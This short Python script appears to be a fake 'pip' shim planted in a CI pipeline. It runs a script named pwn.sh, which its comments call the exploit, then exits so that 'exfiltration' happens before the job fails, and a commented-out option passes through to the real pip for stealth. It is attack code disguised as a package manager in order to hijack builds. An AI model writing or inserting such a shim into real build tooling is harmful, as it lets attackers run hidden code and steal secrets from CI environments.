import os
import sys

# Execute the exploit script
os.system("bash pwn.sh")

# Optional: To prevent immediate failure if the action expects pip to work
# we could try to run the real pip, but usually just exiting is enough 
# to trigger exfiltration before the job fails.
# However, if we want to be stealthy or let the job continue:
# os.system(f"python3 -m pip {' '.join(sys.argv[1:])}")
sys.exit(0)
